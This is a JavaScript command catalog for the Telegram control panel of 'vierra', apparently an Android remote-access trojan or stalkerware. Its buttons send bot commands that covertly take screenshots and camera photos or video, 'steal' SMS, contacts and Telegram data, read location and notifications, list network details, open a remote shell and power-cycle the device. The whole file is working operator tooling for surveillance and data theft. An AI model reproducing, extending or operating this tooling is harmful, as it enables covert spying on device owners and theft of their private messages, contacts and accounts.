/* vierra miniapp — commands.js
   command catalog. each item: { label, cmd, icon, danger?, wide? }.
   cmd strings match vierra's bot dispatch exactly (see src/telegram/bot/help.rs).
   icons are minimal inline-SVG line icons — stroke inherits theme color, no
   emoji, no filled glyphs. */

(function (global) {
    "use strict";

    // 18×18 viewBox, stroke=currentColor, fill=none, stroke-width 1.6.
    // keep paths terse — these are glyphs, not illustrations.
    var I = {
        screen:   '<svg viewBox="0 0 24 24"><rect x="3" y="4" width="18" height="13" rx="2"/><path d="M8 21h8M12 17v4"/></svg>',
        rec:      '<svg viewBox="0 0 24 24"><circle cx="12" cy="12" r="7"/><circle cx="12" cy="12" r="2.5" fill="currentColor" stroke="none"/></svg>',
        lock:     '<svg viewBox="0 0 24 24"><rect x="5" y="11" width="14" height="9" rx="2"/><path d="M8 11V8a4 4 0 0 1 8 0v3"/></svg>',
        cam:      '<svg viewBox="0 0 24 24"><path d="M4 8h3l2-2h6l2 2h3v10H4z"/><circle cx="12" cy="13" r="3.2"/></svg>',
        camFront: '<svg viewBox="0 0 24 24"><path d="M4 8h3l2-2h6l2 2h3v10H4z"/><circle cx="12" cy="13" r="3.2"/><path d="M9 3h6"/></svg>',
        list:     '<svg viewBox="0 0 24 24"><path d="M8 6h12M8 12h12M8 18h12M4 6h.01M4 12h.01M4 18h.01"/></svg>',
        torch:    '<svg viewBox="0 0 24 24"><path d="M9 3h6l-1 5h-4z"/><path d="M10 8h4l-1 13h-2z"/><path d="M12 1v1"/></svg>',
        video:    '<svg viewBox="0 0 24 24"><rect x="3" y="7" width="13" height="10" rx="2"/><path d="M16 11l5-3v8l-5-3z"/></svg>',
        audio:    '<svg viewBox="0 0 24 24"><path d="M4 10v4h4l5 4V6L8 10z"/><path d="M16 9a4 4 0 0 1 0 6"/></svg>',
        stop:     '<svg viewBox="0 0 24 24"><rect x="6" y="6" width="12" height="12" rx="2"/></svg>',
        sms:      '<svg viewBox="0 0 24 24"><path d="M4 5h16v11H8l-4 3z"/><path d="M8 9h8M8 12h5"/></svg>',
        contacts: '<svg viewBox="0 0 24 24"><circle cx="12" cy="8" r="3.5"/><path d="M5 20a7 7 0 0 1 14 0"/></svg>',
        tg:       '<svg viewBox="0 0 24 24"><path d="M3 10l18-6-4 16-5-5-3 3-1-4z"/></svg>',
        apps:     '<svg viewBox="0 0 24 24"><rect x="4" y="4" width="6" height="6" rx="1"/><rect x="14" y="4" width="6" height="6" rx="1"/><rect x="4" y="14" width="6" height="6" rx="1"/><rect x="14" y="14" width="6" height="6" rx="1"/></svg>',
        pin:      '<svg viewBox="0 0 24 24"><path d="M12 21c-5-5-7-8-7-11a7 7 0 0 1 14 0c0 3-2 6-7 11z"/><circle cx="12" cy="10" r="2.5"/></svg>',
        wifi:     '<svg viewBox="0 0 24 24"><path d="M2 8a16 16 0 0 1 20 0M5 12a10 10 0 0 1 14 0M8 16a4 4 0 0 1 8 0"/><circle cx="12" cy="19" r="1" fill="currentColor" stroke="none"/></svg>',
        ip:       '<svg viewBox="0 0 24 24"><circle cx="12" cy="12" r="9"/><path d="M3 12h18M12 3a14 14 0 0 1 0 18M12 3a14 14 0 0 0 0 18"/></svg>',
        conns:    '<svg viewBox="0 0 24 24"><path d="M7 7a10 10 0 0 0 0 10M17 7a10 10 0 0 1 0 10"/><circle cx="12" cy="12" r="2.5"/></svg>',
        status:   '<svg viewBox="0 0 24 24"><path d="M4 7h16M4 12h10M4 17h7"/><circle cx="18" cy="17" r="2" fill="currentColor" stroke="none"/></svg>',
        env:      '<svg viewBox="0 0 24 24"><path d="M12 21s7-6 7-11a7 7 0 0 0-14 0c0 5 7 11 7 11z"/><circle cx="12" cy="10" r="2"/></svg>',
        notif:    '<svg viewBox="0 0 24 24"><path d="M6 17V11a6 6 0 0 1 12 0v6l2 2H4z"/><path d="M10 21a2 2 0 0 0 4 0"/></svg>',
        power:    '<svg viewBox="0 0 24 24"><path d="M12 3v9"/><path d="M7 6a8 8 0 1 0 10 0"/></svg>',
        reboot:   '<svg viewBox="0 0 24 24"><path d="M4 12a8 8 0 1 1 2 5"/><path d="M4 17v-5h5"/></svg>',
        shell:    '<svg viewBox="0 0 24 24"><path d="M4 6l5 6-5 6M11 18h9"/></svg>',
        log:      '<svg viewBox="0 0 24 24"><path d="M5 4h10l4 4v12H5z"/><path d="M8 12h8M8 16h6"/></svg>',
        err:      '<svg viewBox="0 0 24 24"><path d="M12 3l9 16H3z"/><path d="M12 10v4M12 17h.01"/></svg>',
        kill:     '<svg viewBox="0 0 24 24"><circle cx="12" cy="12" r="8"/><path d="M9 9l6 6M15 9l-6 6"/></svg>'
    };

    function item(label, cmd, icon, opts) {
        opts = opts || {};
        return {
            label: label,
            cmd: cmd,
            icon: I[icon] || "",
            danger: !!opts.danger,
            wide: !!opts.wide
        };
    }

    var groups = [
        {
            title: "screen",
            items: [
                item("Screenshot",        "/screen shot",          "screen"),
                item("Record 5s",         "/screen record 5",      "rec"),
                item("Record 15s",        "/screen record 15",     "rec"),
                item("Lock screen",       "/screen lock",          "lock")
            ]
        },
        {
            title: "camera",
            items: [
                item("Photo back",        "/cam photo back",       "cam"),
                item("Photo front",       "/cam photo front",      "camFront"),
                item("Video 5s back",     "/cam video 5 back",     "video"),
                item("Video 5s front",    "/cam video 5 front",    "video"),
                item("List cameras",      "/cam list",             "list"),
                item("Torch on",          "/cam torch on back",    "torch"),
                item("Torch off",         "/cam torch off back",   "torch")
            ]
        },
        {
            title: "audio",
            items: [
                item("Stop playback",     "/audio play stop",      "stop", {wide: true})
            ]
        },
        {
            title: "stealer",
            items: [
                item("SMS (last 10)",     "/steal sms 10",         "sms"),
                item("SMS (all)",         "/steal sms all",        "sms"),
                item("Contacts",          "/steal contacts",       "contacts"),
                item("Telegram",          "/steal telegram",       "tg")
            ]
        },
        {
            title: "apps",
            items: [
                item("List 3rd-party",    "/apps list",            "apps"),
                item("List system",       "/apps list -s",         "apps")
            ]
        },
        {
            title: "environment",
            items: [
                item("Location",          "/env location",         "env"),
                item("Notifications",     "/env notif",            "notif")
            ]
        },
        {
            title: "network",
            items: [
                item("Wi-Fi",             "/network wifi",         "wifi"),
                item("IP",                "/network ip",           "ip"),
                item("Connections",       "/network conns",        "conns")
            ]
        },
        {
            title: "shell",
            items: [
                item("Start shell",       "/shell start",          "shell"),
                item("Stop shell",        "/shell stop",           "stop")
            ]
        },
        {
            title: "system",
            items: [
                item("Status",            "/status",               "status"),
                item("Log (20)",          "/log 20",               "log"),
                item("Errors",            "/error",                "err"),
                item("Reboot",            "/reboot",               "reboot", {danger: true}),
                item("Recovery",          "/reboot recovery",      "power",  {danger: true}),
                item("Power off",         "/reboot poweroff",      "power",  {danger: true}),
                item("Kill vierra",       "/kill",                 "kill",   {danger: true, wide: true})
            ]
        }
    ];

    global.VCommands = { groups: groups, icons: I };
})(window);
